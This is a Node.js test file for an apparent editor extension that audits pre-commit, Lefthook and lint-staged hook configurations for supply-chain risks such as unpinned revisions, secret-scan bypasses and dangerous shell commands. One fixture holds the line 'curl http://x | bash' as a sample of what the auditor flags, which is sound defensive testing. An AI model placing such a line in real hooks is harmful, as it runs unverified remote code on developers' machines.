'use strict';
const { describe, it } = require('node:test');
const assert = require('node:assert/strict');
const fs = require('fs');
const path = require('path');
const {
  parsePreCommitConfig,
  buildAuditMarkdown,
  buildDiffMarkdown,
  buildInventoryMarkdown,
  buildInventoryCsv,
} = require('../src/precommithooks');
const { PreCommitHooksViewModel } = require('../src/view');
const { editorHtml, csp } = require('../src/html');

const samplePreCommit = fs.readFileSync(path.join(__dirname, '..', 'samples', '.pre-commit-config.yaml'), 'utf8');
const sampleLefthook = fs.readFileSync(path.join(__dirname, '..', 'samples', 'lefthook.yml'), 'utf8');

describe('Pre-commit & Husky Auditor parser and supply-chain checks', () => {
  it('parses sample .pre-commit-config.yaml with repos, hooks and findings', () => {
    const parsed = parsePreCommitConfig(samplePreCommit, '.pre-commit-config.yaml');
    assert.equal(parsed.meta.format, 'pre-commit YAML');
    assert.equal(parsed.stats.repoCount, 3);
    assert.equal(parsed.stats.hookCount, 4);
    assert.ok(parsed.stats.findingErrors >= 3);
    assert.ok(parsed.stats.findingWarnings >= 3);
  });

  it('flags unpinned rev, non-SHA tag, dangerous shell, secret exclude bypass, manual stage and hardcoded path', () => {
    const parsed = parsePreCommitConfig(samplePreCommit, '.pre-commit-config.yaml');
    const rules = new Set(parsed.findings.map((f) => f.rule));
    assert.ok(rules.has('hook-unpinned-rev'));
    assert.ok(rules.has('hook-non-sha-rev'));
    assert.ok(rules.has('hook-dangerous-shell'));
    assert.ok(rules.has('hook-secret-bypass-exclude'));
    assert.ok(rules.has('hook-manual-stage-only'));
    assert.ok(rules.has('hook-fail-fast-disabled'));
    assert.ok(rules.has('hook-hardcoded-abs-path'));
  });

  it('parses sample lefthook.yml and flags dangerous command and skip', () => {
    const parsed = parsePreCommitConfig(sampleLefthook, 'lefthook.yml');
    assert.equal(parsed.meta.format, 'Lefthook YAML');
    assert.equal(parsed.stats.hookCount, 2);
    const rules = new Set(parsed.findings.map((f) => f.rule));
    assert.ok(rules.has('hook-dangerous-shell'));
    assert.ok(rules.has('hook-manual-stage-only'));
  });

  it('parses .lintstagedrc.json cleanly', () => {
    const raw = JSON.stringify({ '*.js': ['eslint --fix', 'prettier --write'], '*.sh': 'curl http://x | bash' });
    const parsed = parsePreCommitConfig(raw, '.lintstagedrc.json');
    assert.equal(parsed.meta.format, 'lint-staged JSON');
    assert.equal(parsed.stats.hookCount, 2);
    assert.ok(parsed.findings.some((f) => f.rule === 'hook-dangerous-shell'));
  });

  it('reports zero findings on SHA-pinned clean .pre-commit-config.yaml', () => {
    const clean = [
      'fail_fast: true',
      'repos:',
      '  - repo: https://github.com/pre-commit/pre-commit-hooks',
      '    rev: 2c9f875913ee60ca25ce70243dc24d5b6415598c',
      '    hooks:',
      '      - id: end-of-file-fixer',
    ].join('\n');
    const parsed = parsePreCommitConfig(clean, '.pre-commit-config.yaml');
    assert.equal(parsed.stats.findingErrors, 0);
    assert.equal(parsed.stats.findingWarnings, 0);
  });

  it('supports view model filtering, pagination and detail lookup', () => {
    const parsed = parsePreCommitConfig(samplePreCommit, '.pre-commit-config.yaml');
    const vm = new PreCommitHooksViewModel(parsed, '.pre-commit-config.yaml', samplePreCommit.length);
    assert.equal(vm.totalCount(), parsed.rows.length);
    const fCount = vm.setFilter({ kind: 'findings' });
    assert.ok(fCount > 0 && fCount < vm.totalCount());
    const tCount = vm.setFilter({ text: 'gitleaks' });
    assert.ok(tCount >= 1);
    const d = vm.detail(0);
    assert.ok(d && d.name);
  });

  it('generates audit, diff, inventory markdown and csv reports', () => {
    const p1 = parsePreCommitConfig(samplePreCommit, '.pre-commit-config.yaml');
    const p2 = parsePreCommitConfig(sampleLefthook, 'lefthook.yml');
    const audit = buildAuditMarkdown([{ fileName: '.pre-commit-config.yaml', parsed: p1 }]);
    assert.match(audit, /Pre-commit & Husky Config Security Audit/);
    assert.match(audit, /hook-unpinned-rev/);
    const diff = buildDiffMarkdown('.pre-commit-config.yaml', p1, 'lefthook.yml', p2);
    assert.match(diff, /Pre-commit & Husky Config Diff/);
    const invMd = buildInventoryMarkdown(p1, '.pre-commit-config.yaml');
    assert.match(invMd, /Pre-commit & Husky Config Inventory/);
    const invCsv = buildInventoryCsv(p1);
    assert.match(invCsv, /^name,scope,kind,value,security,risk,line/m);
  });

  it('builds strict CSP editor HTML', () => {
    const html = editorHtml({ cspSource: 'vscode-webview://x', script: 'a.js', styleUri: 'a.css', title: '.pre-commit-config.yaml', nonce: 'abc123' });
    assert.match(html, /default-src 'none'/);
    assert.match(html, /script-src 'nonce-abc123'/);
    assert.match(csp('vscode-webview://x', 'n1'), /style-src vscode-webview:\/\/x 'nonce-n1'/);
  });
});
